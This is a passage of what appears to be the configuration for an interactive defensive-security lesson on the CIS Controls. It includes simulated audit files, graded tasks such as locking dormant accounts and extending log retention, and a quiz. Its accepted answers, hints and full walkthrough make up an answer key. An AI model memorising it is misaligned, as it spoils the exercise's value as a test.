dylan,Dylan Shaw,2026-09-30
edith,Edith Ross,2026-09-12
susan,Susan Blake,2026-11-02
svc_print,Program: printer,2026-11-17
peter,Peter Hall,2026-11-16
mary,Mary Oakley,2026-11-09
roger,Roger Dean,2026-11-18
colin,Colin Frost,2026-11-09
helen,Helen Marsh,2026-11-18
alice,Alice Cook,2026-11-09
joan,Joan Miller,2026-11-18
svc_backup,Program: backup,2026-11-18
keith,Keith Barnes,2026-11-13
carol,Carol Winter,2026-11-13
nora,Nora Field,2026-07-03
svc_oldscan,Program: old scanner,2025-12-11
jason,Jason Webb,2026-11-18
ruth,Ruth Parker,2026-11-02
summer,Summer intern 2026,2026-08-28
frank,Frank Mercer,2026-10-16
paige,Paige Riley,2026-11-16
simon,Simon Hale,2026-11-18
walter,Walter Finch,2026-10-16
tyler,Tyler Marsh,2026-11-18
lily,Lily Bright,2026-11-17
martin,Martin Olson,2026-10-16
grace,Grace Holt,2026-11-16
owen,Owen Price,2026-11-18
`},{path:"/home/learner/audit/programs.csv",age:0,content:`computer,program
WS-02,PDF Reader
WS-11,Tidebrowser
WS-02,Mailbox
WS-22,Tablewright
WS-08,Tablewright
WS-12,Tide Agent
WS-21,Tablewright
WS-23,Mailbox
WS-14,Tablewright
WS-17,Tablewright
WS-21,Tide Agent
WS-15,Mailbox
WS-04,PDF Reader
WS-20,Mailbox
WS-21,DocWriter
WS-20,DocWriter
WS-13,Tablewright
WS-24,Mailbox
WS-16,DocWriter
WS-24,DocWriter
WS-18,Tide Agent
WS-06,CraneView
WS-07,Tidebrowser
WS-18,Tidebrowser
WS-01,DocWriter
WS-05,CraneView
WS-12,Tablewright
WS-05,ShipSync
WS-23,Tablewright
WS-03,Tide Agent
WS-07,PDF Reader
WS-14,Tide Agent
WS-18,DocWriter
WS-01,ShipSync
WS-22,Tidebrowser
WS-04,Tide Agent
WS-08,Mailbox
WS-01,Tide Agent
WS-01,Mailbox
WS-08,Tidebrowser
WS-08,Tide Agent
WS-19,Tidebrowser
WS-19,Mailbox
WS-07,Tide Agent
WS-24,PDF Reader
WS-09,DocWriter
WS-17,Tide Agent
WS-04,Mailbox
WS-13,Mailbox
WS-10,Mailbox
WS-22,DocWriter
WS-12,Mailbox
WS-09,PDF Reader
WS-06,Tide Agent
WS-17,Mailbox
WS-12,ShipSync
WS-05,Tablewright
WS-05,Tidebrowser
WS-16,Tide Agent
WS-12,CraneView
WS-18,Mailbox
WS-10,Tablewright
WS-07,ShipSync
WS-13,Tidebrowser
WS-21,PDF Reader
WS-06,Tidebrowser
WS-17,DocWriter
WS-14,Mailbox
WS-06,ShipSync
WS-08,CraneView
WS-19,Tide Agent
WS-17,ShipSync
WS-10,Tide Agent
WS-05,Tide Agent
WS-09,Tide Agent
WS-11,DocWriter
WS-15,PDF Reader
WS-17,PDF Reader
WS-23,Tidebrowser
WS-10,PDF Reader
WS-16,PDF Reader
WS-16,Mailbox
WS-09,Mailbox
WS-09,ShipSync
WS-15,Tide Agent
WS-04,ShipSync
WS-01,Tablewright
WS-05,DocWriter
WS-03,CraneView
WS-02,Tidebrowser
WS-12,Tidebrowser
WS-04,Tablewright
WS-23,ShipSync
WS-21,Mailbox
WS-16,Tablewright
WS-24,Tide Agent
WS-20,ShipSync
WS-22,ShipSync
WS-23,CraneView
WS-12,DocWriter
WS-11,CraneView
WS-15,DocWriter
WS-18,CraneView
WS-14,DocWriter
WS-13,DocWriter
WS-04,DocWriter
WS-23,DocWriter
WS-16,FreeConvert Toolbar
WS-08,DocWriter
WS-15,Tidebrowser
WS-24,ShipSync
WS-18,Tablewright
WS-22,CraneView
WS-03,ShipSync
WS-09,Tablewright
WS-20,Tablewright
WS-02,Tablewright
WS-20,Tidebrowser
WS-13,Tide Agent
WS-20,CraneView
WS-19,DocWriter
WS-22,Tide Agent
WS-02,ShipSync
WS-24,Tablewright
WS-03,Tidebrowser
WS-22,Mailbox
WS-11,Tablewright
WS-18,ShipSync
WS-06,Tablewright
WS-11,Mailbox
WS-13,PDF Reader
WS-20,Tide Agent
WS-11,Tide Agent
WS-15,Tablewright
WS-08,ShipSync
WS-17,Tidebrowser
WS-03,Tablewright
WS-23,Tide Agent
WS-01,Tidebrowser
WS-06,Mailbox
WS-05,Mailbox
WS-07,DocWriter
WS-10,ShipSync
WS-07,Mailbox
WS-02,Tide Agent
WS-02,DocWriter
WS-10,Tidebrowser
WS-07,Tablewright
WS-11,ShipSync
WS-06,DocWriter
WS-14,Tidebrowser
WS-24,Tidebrowser
WS-14,ShipSync
WS-19,ShipSync
WS-15,ShipSync
WS-04,Tidebrowser
WS-09,Tidebrowser
WS-16,Tidebrowser
WS-03,Mailbox
WS-21,ShipSync
WS-10,DocWriter
WS-13,ShipSync
WS-19,Tablewright
WS-16,ShipSync
WS-21,Tidebrowser
WS-14,CraneView
WS-01,CraneView
WS-03,DocWriter
WS-19,CraneView
`},{path:"/home/learner/audit/allowed.txt",age:90,content:`CraneView
DocWriter
Mailbox
PDF Reader
ShipSync
Tablewright
Tide Agent
Tidebrowser
`},{path:"/home/learner/audit/laptops.csv",age:0,content:`computer,user,system,lock_after_minutes,last_update
WS-01,nora,Windows 11,15,2026-11-10
WS-02,martin,Windows 11,10,2026-11-17
WS-03,paige,Windows 11,10,2026-11-10
WS-04,lily,Windows 11,30,2026-11-10
WS-05,tyler,Windows 11,5,2026-11-17
WS-06,owen,Windows 11,10,2026-11-15
WS-07,jason,Windows 11,10,2026-11-17
WS-08,grace,Windows 11,5,2026-11-15
WS-09,dylan,Windows 11,0,2026-09-22
WS-10,ruth,Windows 11,5,2026-11-10
WS-11,colin,Windows 11,15,2026-11-10
WS-12,mary,Windows 11,10,2026-06-30
WS-13,frank,Windows 11,5,2026-11-10
WS-14,helen,Windows 11,10,2026-11-03
WS-15,peter,Windows 11,5,2026-11-03
WS-16,susan,Windows 11,60,2026-11-15
WS-17,walter,Windows 11,5,2026-11-17
WS-18,edith,Windows 11,10,2026-11-10
WS-19,simon,Windows 11,10,2026-11-03
WS-20,carol,Windows 11,10,2026-11-03
WS-21,roger,Windows 11,0,2026-10-02
WS-22,alice,Windows 11,15,2026-11-15
WS-23,keith,Windows 11,10,2026-11-10
WS-24,joan,Windows 11,5,2026-11-03
`},{path:"/etc/security/pwquality.conf",owner:"root",mode:"644",age:400,content:`# Configuration for systemwide password quality limits
# Minimum acceptable size for the new password
minlen = 8
`},{path:"/etc/logrotate.d/portal",owner:"root",mode:"644",age:400,content:`/var/log/portal/*.log {
    weekly
    rotate 4
    compress
    missingok
}
`}],frames:{lanes:[{id:"which",title:"Which control?",lead:"Ten measures. Under which of these six controls do you find them?",cols:[{id:"c1",t:"1 Enterprise assets"},{id:"c2",t:"2 Software"},{id:"c5",t:"5 and 6 Accounts and access"},{id:"c8",t:"8 Audit logs"},{id:"c11",t:"11 Data recovery"},{id:"c17",t:"17 Incident response"}],count:!1,cards:[{id:"wk",t:"Once a week: deal with computers that nobody knows",want:"c1",no:"It is about devices."},{id:"inv",t:"A list of all laptops, servers and telephones",want:"c1",no:"Enterprise assets are the devices of a company."},{id:"prog",t:"Remove programs that nobody has allowed",want:"c2",no:"It is about programs, not about devices."},{id:"eol",t:"Only programs that still get updates",want:"c2",no:"Look for the control about programs."},{id:"dorm",t:"Lock accounts that nobody has used for 45 days",want:"c5",no:"Accounts have a control of their own."},{id:"adm",t:"Administrators have a second account for daily work",want:"c5",no:"Who may do what? This is about accounts."},{id:"mfa",t:"Second proof for access from outside",want:"c5",no:"It is about the way in: access."},{id:"log",t:"Decide which logs are collected, and for how long",want:"c8",no:"Audit logs."},{id:"rest",t:"A backup that is kept apart from the network",want:"c11",no:"What do you need when everything is encrypted? This is about getting data back."},{id:"tel",t:"A list with the telephone numbers for the bad day",want:"c17",no:"It is needed when something happens."}]},{id:"plan",title:"The plan for small members",lead:"The association asks for an order. Nine measures for a company with twelve people and no security team. What comes in the first month, what this year, what later?",cols:[{id:"now",t:"First month",sub:"Costs hours, not money"},{id:"year",t:"This year",sub:"First group, needs some money or time"},{id:"later",t:"Later",sub:"Second and third group"}],count:!1,cards:[{id:"list",t:"Write a list of all devices and accounts",want:"now",no:"Without it, all the others work in the dark. And it costs an afternoon."},{id:"lock",t:"Lock accounts of people who have left",want:"now",no:"Ten minutes, and one of the most used ways in is closed."},{id:"auto",t:"Switch on automatic updates on all laptops",want:"now",no:"One switch for each laptop."},{id:"phone",t:"Write down who is called when something happens",want:"now",no:"One page of paper."},{id:"mfa",t:"Second proof for mail and access from outside",want:["year","now"],no:"It is in the first group."},{id:"back",t:"Backups that are not connected to the network",want:"year",no:"First group, but somebody has to buy and test something."},{id:"train",t:"Two hours of training for everybody",want:"year",no:"First group. It needs a date and a teacher."},{id:"siem",t:"Collect all logs in one central place, with alarms",want:"later",no:"Useful, but who looks at it in a company of twelve?"},{id:"pen",t:"Order a penetration test",want:"later",no:"Control 18 has no measure in the first group. First close what you know to be open."}]}]},risk:{dossier:{title:"Which group?",judge:"Your recommendation",empty:"Choose a company.",items:[{id:"rope",name:"Keller Ropes",sub:"Nine people",tabs:[{t:"The company",body:"Nine people, one of them looks after the computers beside his work. Orders, invoices, a small website. If everything stands still for two days, it is annoying."}],ask:[{id:"d",label:"Which implementation group?",options:["IG1","IG2","IG3"],want:["IG1"],yes:"Little knowledge, little time, normal data: the first group is made for this.",no:"Small, no expert, no special data. Where does everybody begin?"}]},{id:"port",name:"The harbour authority",sub:"400 people",tabs:[{t:"The company",body:"400 people in several departments, a team of six for computers, two of them for security. Personal data of all captains and crews. There are rules of the state."}],ask:[{id:"d",label:"Which implementation group?",options:["IG1","IG2","IG3"],want:["IG2"],yes:"Several departments, own people for it, sensitive data and rules: the second group. It contains the first one.",no:"There are people for it, and sensitive data. But no attacker with unlimited means is waiting for them."}]},{id:"grid",name:"The electricity grid of the region",sub:"5,000 people",tabs:[{t:"The company",body:"5,000 people, a security team that works day and night. If they fail, 600,000 people have no light, and hospitals run on emergency power. States are interested in such companies."}],ask:[{id:"d",label:"Which implementation group?",options:["IG1","IG2","IG3"],want:["IG3"],yes:"Experts, very high damage and very capable attackers: all 153 safeguards.",no:"How large is the damage, and who could attack them?"}]},{id:"night",name:"The night at WS-12",sub:"Look back",tabs:[{t:"What happened",body:"In lab 4, somebody guessed the password of Mary, through Remote Desktop from the internet. Then he signed in, and nobody asked him for anything else."}],ask:[{id:"d",label:"Which safeguard would have stopped it at the door?",options:["6.4: second proof for remote access","8.10: keep logs for 90 days","11.2: automatic backups","14.1: training for everybody"],want:["6.4: second proof for remote access"],yes:"And it belongs to the first group. The other three are right too, but at this door they would not have helped.",no:"All four are good. Which one stands between the right password and the desktop?"}]}]}}},checks:[{id:"groups",title:"Which group fits which company? Answer the first three entries in **Which group?**",type:"simulated_state",condition:"case.rope == ok && case.port == ok && case.grid == ok",see:{t:"Three groups",id:"s-three-groups"},near:[{k:"if",cond:"case.rope == ok && case.port == ok",html:"Two are right. How many people would sit in the dark?"},{k:"if",cond:"case.port == open",html:"They have two people for security, and rules of the state. But are they a target for states?"}],hints:["Open <code>Which group?</code>. The first three entries are companies.","Nobody for security: IG1. Own people and sensitive data: IG2. Experts, and many people suffer if it fails: IG3.","Keller Ropes <code>IG1</code>, harbour authority <code>IG2</code>, electricity grid <code>IG3</code>."],learnHtml:"Before you check anything, ask how much a company needs. Too little is dangerous, and too much is never finished. Three companies from the region: look at their people, their data, and at what happens when they stand still.",answer:{steps:["Keller Ropes <code>IG1</code>, harbour authority <code>IG2</code>, electricity grid <code>IG3</code>."]},titleHtml:"Which group fits which company? Answer the first three entries in <strong>Which group?</strong>"},{id:"sum",title:"How many safeguards belong to the first group in total?",detail:"`~/audit/controls.csv`, last column. `awk` can add up",type:"answer_submitted",prompt:"Number",accept:["56"],see:{t:"Checking with data",id:"s-checking-with-data"},near:[{k:"ans",v:"153",html:"These are all safeguards, column 3. We look for the first group, column 4."},{k:"prog",name:"awk"}],hints:["<code>awk -F,</code> cuts at every comma. <code>$4</code> is the fourth column.","Skip the heading with <code>NR &gt; 1</code>, add up with <code>n += $4</code>, and print at the end.","<code>awk -F, &#39;NR &gt; 1 {n += $4} END {print n}&#39; ~/audit/controls.csv</code> gives <strong>56</strong>."],learnHtml:"The file <code>controls.csv</code> has all 18 controls. The last column says how many of their safeguards belong to the first group. Add them up. You will use the same line of awk several times today.",answer:{v:"56"},titleHtml:"How many safeguards belong to the first group in total?",detailHtml:"<code>~/audit/controls.csv</code>, last column. <code>awk</code> can add up"},{id:"zero",title:"How many of the 18 controls have nothing at all in the first group?",type:"answer_submitted",prompt:"Number",accept:["3","three"],see:{t:"Checking with data",id:"s-checking-with-data"},near:[{k:"prog",name:"awk"}],hints:["You look for lines in which the fourth column is 0.","<code>awk -F, &#39;NR &gt; 1 &amp;&amp; $4 == 0&#39; ~/audit/controls.csv</code>","There are <strong>3</strong>: Network Monitoring and Defense, Application Software Security, and Penetration Testing."],learnHtml:"The first group does not contain a bit of everything. Some controls are left out completely, because they only make sense when the basics are there. How many are that? Look at which ones they are as well.",answer:{v:"3"},titleHtml:"How many of the 18 controls have nothing at all in the first group?"},{id:"which",title:"Ten measures, six controls. Sort the first board",type:"simulated_state",condition:"lane.which == ok",see:{t:"A list with an order",id:"s-a-list-with-an-order"},near:[{k:"if",cond:"lane.which.n >= 8",html:"Nearly. Look at the red cards."}],hints:["Open the <code>Sorting Board</code>, first tab.","The unknown computer belongs to devices, the program that nobody allowed belongs to software.","Control 1: weekly, list. Control 2: programs, updates. 5 and 6: dormant accounts, second account, second proof. 8: logs. 11: backup. 17: telephone numbers."],learnHtml:"Before you go on, a look at the content. Ten measures as people would say them in a kitchen. Find the control under which they stand. If you are not sure, ask: is it about a device, a program, an account, a log, a copy or a bad day?",answer:{steps:["Control 1: weekly, list.","Control 2: programs, updates. 5 and 6: dormant accounts, second account, second proof. 8: logs. 11: backup. 17: telephone numbers."]},titleHtml:"Ten measures, six controls. Sort the first board"},{id:"soft",title:"**Safeguard 2.3.** One program on the laptops is not on the list of allowed ones. Which one?",detail:"`programs.csv` and `allowed.txt`",type:"answer_submitted",prompt:"Program",accept:["freeconvert toolbar","freeconvert"],see:{t:"Checking with data",id:"s-checking-with-data"},near:[{k:"ans",v:"WS-16",html:"This is the computer. Which program is it?"},{k:"prog",name:"comm"},{k:"prog",name:"grep"}],hints:["You need two sorted lists: all programs without repetition, and the allowed ones.","<code>tail -n +2 ~/audit/programs.csv | cut -d, -f2 | sort -u</code> gives the first list.","<code>comm -23 &lt;(tail -n +2 ~/audit/programs.csv | cut -d, -f2 | sort -u) ~/audit/allowed.txt</code> shows <strong>FreeConvert Toolbar</strong>."],learnHtml:"Now it gets real. Safeguard 2.3 demands that programs which nobody has allowed are removed. There are 24 laptops with seven or eight programs each. Nobody wants to compare that by eye.",answer:{v:"freeconvert toolbar"},titleHtml:"<strong>Safeguard 2.3.</strong> One program on the laptops is not on the list of allowed ones. Which one?",detailHtml:"<code>programs.csv</code> and <code>allowed.txt</code>"},{id:"dorm",title:"**Safeguard 5.3.** How many accounts have not been used for more than 45 days?",detail:"Last sign-in before 4 October 2026",type:"answer_submitted",prompt:"Number",accept:["5","five"],see:{t:"Checking with data",id:"s-checking-with-data"},near:[{k:"ans",v:"6",html:"Did you count the heading as well? Begin with <code>NR &gt; 1</code>."},{k:"prog",name:"awk"}],hints:["The third column is the last sign-in.","<code>awk -F, &#39;NR &gt; 1 &amp;&amp; $3 &lt; &quot;2026-10-04&quot;&#39; ~/audit/accounts.csv</code>","There are <strong>5</strong>: two people who have left, one long absence, one illness, and a program that does not exist any more."],learnHtml:"Safeguard 5.3: accounts that nobody has used for 45 days. The date is written as year, month, day. So it can be compared like a text, from left to right. 45 days ago was 4 October.",answer:{v:"5"},titleHtml:"<strong>Safeguard 5.3.</strong> How many accounts have not been used for more than 45 days?",detailHtml:"Last sign-in before 4 October 2026"},{id:"lock",title:"Two of them exist on this server, `dylan` and `summer`. Lock both, but do not delete them",type:"simulated_state",condition:"locked(dylan) && locked(summer) && account(dylan) && account(summer) && !locked(jason)",see:{t:"Five safeguards at Harbourline",id:"s-five-safeguards-at-harbourline"},near:[{k:"if",cond:"locked(jason)",html:"Jason still works here. Open his account again: <code>sudo usermod -U jason</code>."},{k:"if",cond:"!account(dylan) || !account(summer)",html:"One account is gone. The task was to lock it. Press Reset at the top to begin again."},{k:"if",cond:"locked(dylan)",html:"Dylan is locked. Now summer."},{k:"if",cond:"locked(summer)",html:"summer is locked. Now dylan."},{k:"prog",name:"usermod"},{k:"prog",name:"passwd"}],hints:["Locking an account is a job for <code>usermod</code> or <code>passwd</code>, with sudo.","The option is <code>-L</code> for usermod, and <code>-l</code> for passwd.","<code>sudo usermod -L dylan</code>, then <code>sudo usermod -L summer</code>"],learnHtml:"Two of the five have an account on this server. Dylan has gone to a competitor, and the summer intern is back at school. Lock both. Do not delete them: files belong to them, and perhaps somebody has questions later.",answer:{cmds:["sudo usermod -L dylan","sudo usermod -L summer"]},titleHtml:"Two of them exist on this server, <code>dylan</code> and <code>summer</code>. Lock both, but do not delete them"},{id:"len",title:"**Safeguard 5.2.** Without a second proof, a password should have at least 14 characters. Set this on the server",detail:"`/etc/security/pwquality.conf`",type:"simulated_state",condition:"has(/etc/security/pwquality.conf, /^\\s*minlen\\s*=\\s*(1[4-9]|[2-9]\\d)\\s*$/m)",see:{t:"Five safeguards at Harbourline",id:"s-five-safeguards-at-harbourline"},near:[{k:"if",cond:"has(/etc/security/pwquality.conf, /^\\s*#\\s*minlen\\s*=\\s*14/m)",html:"The line begins with #. Then it is only a comment."},{k:"cmd",re:"^sed .*pwquality",fl:"",html:"The file belongs to root. Put <code>sudo</code> before it."},{k:"prog",name:"sed"},{k:"prog",name:"nano"}],hints:["<code>cat /etc/security/pwquality.conf</code> shows the line with <code>minlen</code>.","Change it with an editor and sudo, or with sed.","<code>sudo sed -i &#39;s/^minlen = .*/minlen = 14/&#39; /etc/security/pwquality.conf</code>"],learnHtml:"On this server there is no second proof. Then the safeguard demands 14 characters. At the moment, 8 are enough. The setting stands in one line of a file, and it counts for every new password.",answer:{cmds:["sudo sed -i 's/^minlen = .*/minlen = 14/' /etc/security/pwquality.conf"]},titleHtml:"<strong>Safeguard 5.2.</strong> Without a second proof, a password should have at least 14 characters. Set this on the server",detailHtml:"<code>/etc/security/pwquality.conf</code>"},{id:"screen",title:"**Safeguard 4.3.** A laptop must lock itself after 15 minutes at the latest. How many do not?",detail:"Careful, 0 means never",type:"answer_submitted",prompt:"Number",accept:["4","four"],see:{t:"Checking with data",id:"s-checking-with-data"},near:[{k:"ans",v:"2",html:"These are the ones with 30 and 60 minutes. And what does 0 mean?"},{k:"prog",name:"awk"}],hints:["0 does not mean &quot;at once&quot;. It means &quot;never&quot;.","You need two conditions, connected with &quot;or&quot;: larger than 15, or equal to 0.","<code>awk -F, &#39;NR &gt; 1 &amp;&amp; ($4 &gt; 15 || $4 == 0)&#39; ~/audit/laptops.csv | wc -l</code> gives <strong>4</strong>."],learnHtml:"Somebody goes for lunch, and the laptop stays open. Safeguard 4.3 says: lock after 15 minutes at the latest. The file <code>laptops.csv</code> has the setting of every laptop. Read the README before you count. One value means something else than you think.",answer:{v:"4"},titleHtml:"<strong>Safeguard 4.3.</strong> A laptop must lock itself after 15 minutes at the latest. How many do not?",detailHtml:"Careful, 0 means never"},{id:"days",title:"**Safeguard 8.10.** The log of the portal is changed every week, and four old files are kept. How many days can you look back?",detail:"`/etc/logrotate.d/portal`",type:"answer_submitted",prompt:"Days",accept:["28","28 days"],see:{t:"Five safeguards at Harbourline",id:"s-five-safeguards-at-harbourline"},near:[{k:"ans",v:"4",html:"These are weeks. How many days?"},{k:"ans",v:"30",html:"Count exactly: 4 times 7."},{k:"prog",name:"cat"}],hints:["<code>cat /etc/logrotate.d/portal</code>","<code>weekly</code> and <code>rotate 4</code>.","Four weeks are <strong>28</strong> days."],learnHtml:"Imagine you notice an attack that began seven weeks ago. How far back can you look? The file for logrotate has two words that you must multiply: how often a new file is begun, and how many old ones are kept.",answer:{v:"28"},titleHtml:"<strong>Safeguard 8.10.</strong> The log of the portal is changed every week, and four old files are kept. How many days can you look back?",detailHtml:"<code>/etc/logrotate.d/portal</code>"},{id:"keep",title:"The safeguard demands at least 90 days. Change the settings",type:"simulated_state",condition:"has(/etc/logrotate.d/portal, /weekly[\\s\\S]*rotate\\s+(1[3-9]|[2-9]\\d|\\d{3,})\\b|daily[\\s\\S]*rotate\\s+(9\\d|\\d{3,})\\b|monthly[\\s\\S]*rotate\\s+([4-9]|\\d{2,})\\b/) && has(/etc/logrotate.d/portal, /\\/var\\/log\\/portal/)",see:{t:"Five safeguards at Harbourline",id:"s-five-safeguards-at-harbourline"},near:[{k:"if",cond:"has(/etc/logrotate.d/portal, /weekly[\\s\\S]*rotate 12\\b/)",html:"12 weeks are 84 days. It needs one more."},{k:"cmd",re:"^sed .*logrotate",fl:"",html:"The file belongs to root. Put <code>sudo</code> before it."},{k:"if",cond:"has(/etc/logrotate.d/portal, /weekly[\\s\\S]*rotate 9\\d\\b/)",html:"This counts weeks, so you would keep nearly two years. It is allowed, but does the disk have room for it? 13 are enough."},{k:"prog",name:"sed"},{k:"prog",name:"nano"}],hints:["12 weeks are 84 days. That is not enough.","13 weeks are 91 days. The file belongs to root.","<code>sudo sed -i &#39;s/rotate 4/rotate 13/&#39; /etc/logrotate.d/portal</code>"],learnHtml:"28 days are too few, the safeguard demands 90. You only have to change one number. Think: how many weeks do you need, so that it is at least 90 days?",answer:{cmds:["sudo sed -i 's/rotate 4/rotate 13/' /etc/logrotate.d/portal"]},titleHtml:"The safeguard demands at least 90 days. Change the settings"},{id:"night",title:"Look back at the night on WS-12: which safeguard would have stopped it at the door?",type:"simulated_state",condition:"case.night == ok",see:{t:"From the check to a plan",id:"s-from-the-check-to-a-plan"},near:[{k:"if",cond:"case.night == open",html:"He knew the password. Which safeguard asks for more than a password?"}],hints:["Open the last entry in <code>Which group?</code>","He had the right password. What would have been missing?","6.4: second proof for remote access."],learnHtml:"Now connect both worlds. You know the night on WS-12 from lab 4. Four safeguards that all sound good. But only one of them stands exactly at the door through which he came.",answer:{steps:["6.4: second proof for remote access."]},titleHtml:"Look back at the night on WS-12: which safeguard would have stopped it at the door?"},{id:"plan",title:"Write the recommendation for the small members: sort the second board, *The plan for small members*",type:"simulated_state",condition:"lane.plan == ok",see:{t:"From the check to a plan",id:"s-from-the-check-to-a-plan"},near:[{k:"if",cond:"lane.plan.pen == year",html:"Control 18 has nothing in the first group. First close what you know."},{k:"if",cond:"lane.plan.n >= 7",html:"Nearly. Look at the red cards."}],hints:["Second tab of the Sorting Board. What costs only hours, and nothing else?","What stands in the first group, but needs money, a date or a test? And what needs somebody who looks at it every day?","First month: list, lock accounts, automatic updates, telephone numbers. This year: second proof, backups, training. Later: central logs, penetration test."],learnHtml:"Finish with something that helps. The association wants a page for companies with twelve people. Sort nine measures by when they can be done. The best plan is the one that somebody really begins.",answer:{steps:["First month: list, lock accounts, automatic updates, telephone numbers.","This year: second proof, backups, training.","Later: central logs, penetration test."]},titleHtml:"Write the recommendation for the small members: sort the second board, <em>The plan for small members</em>"}],flags:[],quiz:[{id:"q1",prompt:"Why are the lists of devices and programs Controls 1 and 2?",options:["You cannot protect or update what you do not know","Because attackers begin there","The order is by chance","Because they are the most expensive ones and should be paid at the beginning"],correct:0,explanation:"Nearly every other control needs these lists: which computers get updates, where a log is missing, which account belongs to whom.",promptHtml:"Why are the lists of devices and programs Controls 1 and 2?",optionsHtml:["You cannot protect or update what you do not know","Because attackers begin there","The order is by chance","Because they are the most expensive ones and should be paid at the beginning"],explHtml:"Nearly every other control needs these lists: which computers get updates, where a log is missing, which account belongs to whom."},{id:"q2",prompt:"What is Implementation Group 1?",options:["All safeguards that cost less than 100 pounds","The first of the 18 controls, about devices","A team of experts of CIS that visits companies","The 56 safeguards with which every company should begin"],correct:3,explanation:"IG1 takes pieces out of most controls. IG2 adds 74 to it, IG3 another 23. Together 153.",promptHtml:"What is Implementation Group 1?",optionsHtml:["All safeguards that cost less than 100 pounds","The first of the 18 controls, about devices","A team of experts of CIS that visits companies","The 56 safeguards with which every company should begin"],explHtml:"IG1 takes pieces out of most controls. IG2 adds 74 to it, IG3 another 23. Together 153."},{id:"q3",prompt:"An account has not been used for 60 days. Why lock it, and not delete it at once?",options:["The person may come back, and files hang on the account","Deleting is forbidden by law","A locked account is still a danger, so it stays visible","Because a deleted account can be guessed more easily by an attacker"],correct:0,explanation:"Locked, it is useless for an attacker, but nothing is lost. Delete later, by a fixed rule.",promptHtml:"An account has not been used for 60 days. Why lock it, and not delete it at once?",optionsHtml:["The person may come back, and files hang on the account","Deleting is forbidden by law","A locked account is still a danger, so it stays visible","Because a deleted account can be guessed more easily by an attacker"],explHtml:"Locked, it is useless for an attacker, but nothing is lost. Delete later, by a fixed rule."},{id:"q4",prompt:"The logs are kept for 28 days. An attacker came in 60 days ago. What is the problem?",options:["The attacker can read the logs of the first month and learn from them","There is none, 28 days are the rule","The logs are too large","The beginning is gone, and nobody can say how he came in"],correct:3,explanation:"Many attacks are noticed late. That is why safeguard 8.10 demands at least 90 days.",promptHtml:"The logs are kept for 28 days. An attacker came in 60 days ago. What is the problem?",optionsHtml:["The attacker can read the logs of the first month and learn from them","There is none, 28 days are the rule","The logs are too large","The beginning is gone, and nobody can say how he came in"],explHtml:"Many attacks are noticed late. That is why safeguard 8.10 demands at least 90 days."},{id:"q5",prompt:"What is the difference between the NIST CSF and the CIS Controls?",options:["The CSF names goals, the Controls name concrete measures","The CSF is for America, the CIS Controls are for Europe","One of them is a law","The CSF is technical, the Controls are for the management"],correct:0,explanation:'"Accounts are managed" is a goal. "Lock them after 45 days" is a measure. Many companies use both.',promptHtml:"What is the difference between the NIST CSF and the CIS Controls?",optionsHtml:["The CSF names goals, the Controls name concrete measures","The CSF is for America, the CIS Controls are for Europe","One of them is a law","The CSF is technical, the Controls are for the management"],explHtml:"&quot;Accounts are managed&quot; is a goal. &quot;Lock them after 45 days&quot; is a measure. Many companies use both."}],groups:[{title:"Who needs how much?",checks:["groups","sum","zero","which"]},{title:"Checking Harbourline",checks:["soft","dorm","lock","len","screen"]},{title:"Logs that last",checks:["days","keep"]},{title:"What we recommend",checks:["night","plan"]}],walk:`<ol>
<li>Keller Ropes IG1, harbour authority IG2, electricity grid IG3.</li>
<li><code>awk -F, &#39;NR &gt; 1 {n += $4} END {print n}&#39; ~/audit/controls.csv</code>: 56.</li>
<li>Controls 13, 16 and 18: 3.</li>
<li>Board: devices, programs, accounts, logs, backup, telephone list.</li>
<li><code>comm -23</code> as above: FreeConvert Toolbar.</li>
<li><code>awk -F, &#39;NR &gt; 1 &amp;&amp; $3 &lt; &quot;2026-10-04&quot;&#39; ~/audit/accounts.csv | wc -l</code>: 5.</li>
<li><code>sudo usermod -L dylan</code>, <code>sudo usermod -L summer</code>.</li>
<li><code>minlen = 14</code>.</li>
<li><code>awk -F, &#39;NR &gt; 1 &amp;&amp; ($4 &gt; 15 || $4 == 0)&#39; ~/audit/laptops.csv | wc -l</code>: 4.</li>
<li>4 weeks are 28 days.</li>
<li><code>sudo sed -i &#39;s/rotate 4/rotate 13/&#39; /etc/logrotate.d/portal</code>: 91 days.</li>
<li>6.4, second proof for remote access.</li>
<li>First month: list, lock, updates, telephone numbers. This year: second proof, backups, training. Later: central logs, penetration test.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How the 18 controls are ordered, and why</li>
<li>The three implementation groups</li>
<li>How to check a measure with real data, and not with a feeling</li>
<li>To repair accounts, passwords and logs on a server</li>
</ul>
<h2 id="s-a-list-with-an-order">A list with an order</h2>
<p>The CSF told you <em>what</em> should be true. The <strong>CIS Critical Security Controls</strong> tell you <em>what to do</em>. They come from the Center for Internet Security, a non-profit organisation. Many experts looked at which attacks really happen, and which measures stop them. The current version is <strong>8.1</strong>, from June 2024. You can download it without paying, after you have left your name.</p>
<p>There are <strong>18 controls</strong>. Each one contains several <strong>safeguards</strong>, single measures with a number such as 5.3. Many of them have a clear limit: every week, 45 days, 90 days. So you can check them.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Nr</th>
<th>Control</th>
<th>In simple words</th>
</tr>
</thead>
<tbody><tr>
<td>1</td>
<td>Inventory and Control of Enterprise Assets</td>
<td>Which devices do we have?</td>
</tr>
<tr>
<td>2</td>
<td>Inventory and Control of Software Assets</td>
<td>Which programs run on them?</td>
</tr>
<tr>
<td>3</td>
<td>Data Protection</td>
<td>Where are our data, who may see them?</td>
</tr>
<tr>
<td>4</td>
<td>Secure Configuration of Enterprise Assets and Software</td>
<td>Safe settings</td>
</tr>
<tr>
<td>5, 6</td>
<td>Account Management, Access Control Management</td>
<td>Who has an account, and what may he do?</td>
</tr>
<tr>
<td>7</td>
<td>Continuous Vulnerability Management</td>
<td>Updates and holes</td>
</tr>
<tr>
<td>8</td>
<td>Audit Log Management</td>
<td>Which logs, and for how long?</td>
</tr>
<tr>
<td>9, 10</td>
<td>Email and Web Browser Protections, Malware Defenses</td>
<td>The usual ways in</td>
</tr>
<tr>
<td>11</td>
<td>Data Recovery</td>
<td>Backups</td>
</tr>
<tr>
<td>12, 13</td>
<td>Network Infrastructure Management, Network Monitoring and Defense</td>
<td>The network</td>
</tr>
<tr>
<td>14</td>
<td>Security Awareness and Skills Training</td>
<td>The people</td>
</tr>
<tr>
<td>15, 16</td>
<td>Service Provider Management, Application Software Security</td>
<td>Suppliers and own programs</td>
</tr>
<tr>
<td>17, 18</td>
<td>Incident Response Management, Penetration Testing</td>
<td>When it happens, and the test</td>
</tr>
